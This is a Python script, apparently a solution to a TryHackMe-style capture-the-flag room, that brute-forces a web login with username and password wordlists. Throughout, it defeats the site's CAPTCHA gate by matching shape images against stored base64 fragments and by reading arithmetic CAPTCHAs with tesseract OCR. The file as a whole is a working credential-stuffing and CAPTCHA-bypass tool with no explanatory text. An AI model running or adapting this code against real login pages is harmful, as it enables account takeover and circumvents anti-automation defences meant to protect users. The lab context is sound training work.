#!/usr/bin/env python3
"""Solve the local CTF's image gate and try the two supplied wordlists."""

import argparse
import base64
import itertools
import operator
import re
import subprocess
import sys
import time
from pathlib import Path

import requests
from bs4 import BeautifulSoup


SHAPES = {
    "circle": "PeZ7dZ5+Z93w+cz4zDbSDstRZGnqOljqKFbiOYwWu49T6Mtg8",
    "square": "TmpBGEDx7wKWoiS4ARtXYMMa3AwJsAQKXIMLcA92LoCGgrgCGhpsgfvu3IyveA",
    "triangle": "1icoweuEUzHY/IV/opz4Nc56C/vB39X5+C35OfoNH8d2/wWHa/fr",
}
OPERATORS = {"+": operator.add, "-": operator.sub, "*": operator.mul, "/": operator.floordiv}
EXPRESSION = re.compile(r"(\d+)\s*([+*\-/])\s*(\d+)")
FLAG = re.compile(r"THM\{[^}\s]+\}")


def captcha_answer(html: str) -> str:
    soup = BeautifulSoup(html, "html.parser")
    image = soup.find("img")
    field = soup.find("input", {"name": "captcha"})
    if image is None or field is None:
        raise RuntimeError("Captcha gate is present without its image or input")
    image_data = image.get("src", "").split(",", 1)[-1]
    if field.get("placeholder") == "shape":
        matches = [label for label, marker in SHAPES.items() if marker in image_data]
        if len(matches) != 1:
            raise RuntimeError(f"Unrecognised shape ({len(image_data)} image characters)")
        return matches[0]

    png = base64.b64decode(image_data)
    result = subprocess.run(
        ["tesseract", "stdin", "stdout", "--psm", "7"],
        input=png,
        stdout=subprocess.PIPE,
        stderr=subprocess.DEVNULL,
        check=True,
    )
    observed = result.stdout.decode(errors="replace").strip()
    expression = EXPRESSION.search(observed)
    if expression is None:
        raise RuntimeError(f"OCR did not return a two-number expression: {observed!r}")
    left, symbol, right = expression.groups()
    return str(OPERATORS[symbol](int(left), int(right)))


def is_gate(html: str) -> bool:
    return "You need to successfully solve 3 captchas in a row" in html


def send(session: requests.Session, url: str, data: dict[str, str]) -> requests.Response:
    for attempt in range(5):
        try:
            return session.post(url, data=data, timeout=15)
        except requests.RequestException:
            if attempt == 4:
                raise
            time.sleep(1)
    raise AssertionError("unreachable")


def try_pair(session: requests.Session, url: str, username: str, password: str) -> str | None:
    response = send(session, url, {"username": username, "password": password})
    for round_number in range(20):
        if not is_gate(response.text):
            hit = FLAG.search(response.text)
            if hit:
                return hit.group()
            if "Invalid username or password" in response.text:
                return None
            raise RuntimeError(f"Unexpected login response ({response.status_code}, {len(response.content)} bytes)")
        answer = captcha_answer(response.text)
        response = send(session, url, {"captcha": answer})
        if not is_gate(response.text):
            # The CAPTCHA unlocks the form; credentials must be submitted again.
            response = send(session, url, {"username": username, "password": password})
    raise RuntimeError(f"Captcha gate did not clear for {username} after 20 rounds")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("target", help="Base URL, for example http://10.x.x.x")
    parser.add_argument("--users", type=Path, default=Path("usernames.txt"))
    parser.add_argument("--passwords", type=Path, default=Path("passwords.txt"))
    parser.add_argument("--test", metavar="USER:PASS", help="Test only one credential pair")
    parser.add_argument("--max-pairs", type=int, default=0)
    args = parser.parse_args()
    if args.test:
        candidates = [tuple(args.test.split(":", 1))]
    else:
        users = [x.strip() for x in args.users.read_text().splitlines() if x.strip()]
        passwords = [x.strip() for x in args.passwords.read_text().splitlines() if x.strip()]
        candidates = itertools.product(users, passwords)

    url = args.target.rstrip("/") + "/login"
    session = requests.Session()
    for number, (username, password) in enumerate(candidates, 1):
        if args.max_pairs and number > args.max_pairs:
            break
        flag = try_pair(session, url, username, password)
        if number % 25 == 0 or flag:
            print(f"Tried {number} pairs; most recent: {username}", flush=True)
        if flag:
            print(f"SUCCESS username={username} password={password} flag={flag}", flush=True)
            return 0
    print(f"No credential pair succeeded after {number} attempts", file=sys.stderr)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
